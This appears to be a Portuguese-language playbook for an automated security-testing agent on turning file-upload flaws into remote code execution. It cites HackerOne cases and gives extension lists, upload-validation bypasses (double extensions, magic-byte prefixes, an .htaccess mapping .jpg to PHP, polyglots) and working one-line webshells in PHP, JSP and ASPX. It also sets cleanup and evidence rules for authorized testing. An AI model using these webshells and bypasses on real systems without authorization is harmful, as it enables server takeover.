---
title: RCE — Upload de arquivo e webshell
tags: [rce, upload, webshell, php, jsp, aspx, extensao, magic-byte, htaccess, path-traversal]
upstream: hexbrainai.com (HackerOne #506646 Starbucks, #854032 Mail.ru, #768322 Concrete CMS, #666716 ok.ru, #1890284 TikTok, #833080 Slack, #458842 Valve)
---

# RCE — upload de arquivo e webshell

> Upload vira RCE quando o arquivo **executável** é aceito e servido de um
> diretório interpretado pelo servidor. A prova é **executar um comando** via
> webshell — não basta o upload retornar `200`.

## Quando usar

- Endpoints de upload: avatar, logo, anexo, import, documento, mídia, tema,
  plugin.
- O servidor é PHP, JSP/Tomcat, ASPX/IIS, Node com arquivos estáticos.
- O upload permite escolher/alterar extensão, content-type ou nome.

## 1. Testar execução, não só upload

Caso Starbucks #506646: upload de avatar com extensão trocada para `.asp` →
"malicious files on the server and run any os command". Mail.ru #854032 e ok.ru
#666716: upload irrestrito → shell. Concrete CMS #768322: file manager com
"Reverse Shell".

Fluxo:

1. Suba um arquivo com conteúdo de comando e extensão interpretável.
2. Descubra a URL/caminho onde ele é servido.
3. Acesse a URL e verifique se o código **executou** (ex.: `id` na resposta).

## 2. Extensões por stack

| Stack | Extensões |
|---|---|
| PHP | `.php .php3 .php4 .php5 .phtml .phar .inc` |
| ASP/ASPX | `.asp .aspx .ashx .asmx .config` |
| JSP/Tomcat | `.jsp .jspx .jsw .jsv .jspf` |
| Node/Express static | só executa se houver RCE de dependência |
| Python (Flask/Jinja) | não executa upload direto |

## 3. Bypass de validação

| Defesa | Bypass |
|---|---|
| bloqueia `.php` | `.phtml`, `.php5`, `.PhP` (case), `.php.jpg` (extensão dupla) |
| checa só a última extensão | `shell.php.jpg` (se o servidor usa a 1ª) |
| checa só o content-type | envie `image/jpeg` com corpo PHP |
| checa magic bytes | prefixe `GIF89a;`/`\xFF\xD8\xFF` + código PHP |
| renomeia para `.jpg` | upload `.htaccess` que mapeia `.jpg`→PHP (Apache) |
| valida dimensões | imagem polyglot (JPEG válido + PHP no comentário) |
| bloqueia `../` | encoding `%2e%2e%2f`, `..%5c` (ver traversal) |

Exemplo de `.htaccess` (Apache):

```apache
AddType application/x-httpd-php .jpg
```

Exemplo polyglot (magic bytes + payload):

```
GIF89a;
<?php system($_GET['c']); ?>
```

## 4. Web shell mínimo (prova)

```php
<?php echo shell_exec($_GET['c']); ?>
```

```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>
```

```aspx
<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe","/c "+Request["c"]); %>
```

Acesse com `?c=id` e registre a saída. **Não** deixe o shell ativo ao final; se
possível, remova o arquivo após a prova.

## 5. Onde o arquivo é servido (o ponto crítico)

Upload bem-sucedido sem URL executável **não é RCE**. Descubra:

- caminho de retorno da API (campo `url`/`path`);
- diretório estático (`/uploads/`, `/files/`, `/media/`);
- se está atrás de CDN (pode servir sem executar);
- se há endpoint de "download" que força interpretação.

Se o arquivo é servido como `application/octet-stream`/estático, você tem
**stored XSS/info leak**, não RCE.

## 6. Chains com upload

- upload + **LFI** (incluir o arquivo enviado) → execução;
- upload + **path traversal** no nome → escrever em webroot (ver
  `rce-sqli-traversal-e-ssrf-to-rce`);
- upload de **plugin/tema** (Nextcloud #546753) → código no contexto da app;
- upload de **snippet** com extensão enganosa (Slack #833080).

## Evidência mínima (`record_finding`)

- `endpoint` de upload + nome/extensão/content-type enviados.
- `evidence`: URL onde o arquivo é servido + resposta com saída de `id`
  (ex.: `?c=id`).
- `control_evidence`: upload de arquivo benigno (`.txt`) e acesso mostrando que
  **não** executa; e a extensão original bloqueada (se testada).
- `contexto`: usuário do processo web.

## Cobertura (`record_coverage`)

- `extensao` — quais extensões aceitas?
- `bypass` — magic-byte/case/dupla-extensão necessários?
- `execucao` — a URL executa o código?
- `contexto` — usuário/host.
- `cleanup` — arquivo removido após a prova?

## Falsos positivos e kill signals

- Upload `200` mas o arquivo é servido como **estático** (não executa).
- Extensão forçada pelo servidor (renomeia para `.jpg`) e sem `.htaccess`.
- Arquivo em bucket S3/CDN (nunca executado).
- "Executou" só porque você viu o **código-fonte** na resposta (não rodou).
- Antivírus remove o webshell (registre a limitação).

## Orçamento e parada

- Sempre confirme a **URL executável** antes de dizer "RCE".
- Uma prova `?c=id` basta; não instale backdoor persistente.
- Remova o arquivo enviado ao final; se não puder, documente.
